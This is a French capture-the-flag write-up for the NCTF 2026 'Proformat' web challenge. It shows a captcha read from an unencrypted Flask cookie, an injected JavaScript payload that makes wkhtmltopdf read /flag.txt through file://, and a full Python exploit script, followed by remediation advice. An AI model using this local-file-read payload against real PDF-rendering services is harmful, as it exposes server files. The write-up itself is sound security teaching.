---
title: "NCTF 2026 : Proformat (SSRF/LFI via wkhtmltopdf)"
description: "Un générateur de factures PDF rend le HTML de l'utilisateur : lire des fichiers du serveur via wkhtmltopdf."
date: 2026-11-30 10:00:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | NCTF 2026 (CTF national du Togo) |
| **Catégorie** | Web |
| **Flag** | `NCTF{3843b4b3d9cc134836e72b3d}` |
| **Résolu par** | **5KY11D01** |

---

![Proformat : aperçu](/assets/img/posts/nctf/nctf-proformat-01-brief.svg){: .shadow .rounded-10 }


### Write-up de Proformat

Proformat est un générateur de factures proforma en ligne : on remplit un formulaire, le serveur fabrique un PDF avec **wkhtmltopdf** et le renvoie. Le piège est une double faille : la réponse du captcha est stockée en clair dans le cookie de session Flask, et le générateur de PDF rend le HTML utilisateur **sans l'échapper**. Comme wkhtmltopdf 0.12.6.1 est en réalité un mini-navigateur qui exécute le JavaScript et autorise le schéma `file://`, on injecte du JS qui lit `/flag.txt` (SSRF/LFI) et l'écrit dans le PDF, qui devient le canal d'exfiltration.

> L'URL d'instance ci-dessous est propre à chaque joueur et éphémère.
{: .prompt-info }

#### Étape 1 : explorer l'application

```bash
curl -s https://am2mc2kumwyzsoe4.t.ctf.tg/ | grep -iE 'input|captcha|form|textarea'
```

```html
<form method="POST" action="/proforma">
  <input name="client" placeholder="Nom du client">
  <input name="item" placeholder="Article">
  <input name="amount" placeholder="Montant">
  <textarea name="notes" placeholder="Notes libres"></textarea>
  <input name="captcha" placeholder="Recopiez le code">
```

Il y a un champ libre `notes` (idéal pour injecter du HTML/JS) et un `captcha` obligatoire.

#### Étape 2 : lire la réponse du captcha dans le cookie

Le cookie `session` de Flask a la forme `PAYLOAD.TIMESTAMP.SIGNATURE`. Le payload est signé (non modifiable) mais **pas chiffré**, donc son base64 est lisible :

```bash
curl -s -c cookies.txt https://am2mc2kumwyzsoe4.t.ctf.tg/ >/dev/null
echo "eyJjYXB0Y2hhX2Fuc3dlciI6Ijg0MjE3In0" | base64 -d; echo
# {"captcha_answer":"84217"}
```

La réponse du captcha est lisible directement dans le cookie. Stocker une donnée de sécurité en clair côté client est déjà une faille.

#### Étape 3 : le payload JavaScript

Placé dans le champ `notes` :

```html
<pre id="o"></pre>
<script>
  var x = new XMLHttpRequest();
  x.open("GET", "file:///flag.txt", false);   // synchrone : attend la réponse
  x.send();
  document.getElementById("o").innerText = "LEAKSTART" + x.responseText + "LEAKEND";
</script>
```

Les marqueurs `LEAKSTART` / `LEAKEND` rendent le flag facile à retrouver dans le PDF.

> wkhtmltopdf ne peut lire **qu'un seul fichier par requête**. Plusieurs `file://` d'un coup le font planter avec `ContentNotFoundError`, donc on cible directement `/flag.txt`.
{: .prompt-warning }

#### Étape 4 : soumettre et extraire

```python
import requests, base64, json, re, subprocess

U = "https://am2mc2kumwyzsoe4.t.ctf.tg"
s = requests.Session()
s.get(U + "/")

raw = s.cookies.get("session")
payload_b64 = raw.split(".")[0]
payload_b64 += "=" * (-len(payload_b64) % 4)
captcha = json.loads(base64.urlsafe_b64decode(payload_b64))["captcha_answer"]

notes = ('<pre id=o></pre><script>var x=new XMLHttpRequest();'
         'x.open("GET","file:///flag.txt",false);x.send();'
         'document.getElementById("o").innerText="LEAKSTART"+x.responseText+"LEAKEND";'
         '</script>')

r = s.post(U + "/proforma", data={"client":"ACME","item":"Service","amount":"100",
                                  "notes":notes, "captcha":captcha})
uuid = re.search(r'/proforma/([0-9a-f-]{36})', r.text).group(1)
pdf = s.get(f"{U}/proforma/{uuid}/pdf").content
open("facture.pdf","wb").write(pdf)
txt = subprocess.run(["pdftotext","facture.pdf","-"], capture_output=True, text=True).stdout
print(re.search(r"LEAKSTART(.*?)LEAKEND", txt, re.S).group(1).strip())
# NCTF{3843b4b3d9cc134836e72b3d}
```

**Flag :** `NCTF{3843b4b3d9cc134836e72b3d}`

#### La logique et les failles

Deux failles se combinent. Le captcha est stocké en clair dans le cookie Flask signé mais non chiffré, ce qui le rend inutile. La faille principale est une **incohérence d'échappement** : l'aperçu web utilise Jinja2 avec `autoescape` (notre code est inerte à l'écran), mais la génération PDF construit le HTML avec une **f-string non échappée**, injectant notre `<script>` tel quel. wkhtmltopdf 0.12.6.1 exécute le JavaScript et autorise `file://`, d'où une injection HTML/JS côté serveur menant à une **SSRF/LFI**. Le PDF renvoyé est le canal d'exfiltration.

#### Comment corriger toutes les failles

- **Échapper le HTML partout.** Utiliser le même moteur de gabarit avec auto-échappement pour la page et le PDF ; ne jamais injecter d'entrée utilisateur via une f-string. Mieux, n'autoriser que du texte brut.
- **Durcir ou remplacer wkhtmltopdf.** `--disable-javascript`, `--disable-local-file-access`, pas de réseau ni de `file://` ; idéalement un générateur de PDF qui ne rend pas de HTML arbitraire, isolé dans un conteneur sans accès au système de fichiers ni au réseau.
- **Ne jamais stocker un secret de sécurité côté client.** Garder la réponse du captcha en session serveur ; chiffrer le cookie, pas seulement le signer.
- **Isoler le processus de rendu** (sandbox, utilisateur non privilégié) pour qu'une injection ne puisse lire aucun fichier sensible.


![Proformat : exécution](/assets/img/posts/nctf/nctf-proformat-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **5KY11D01***
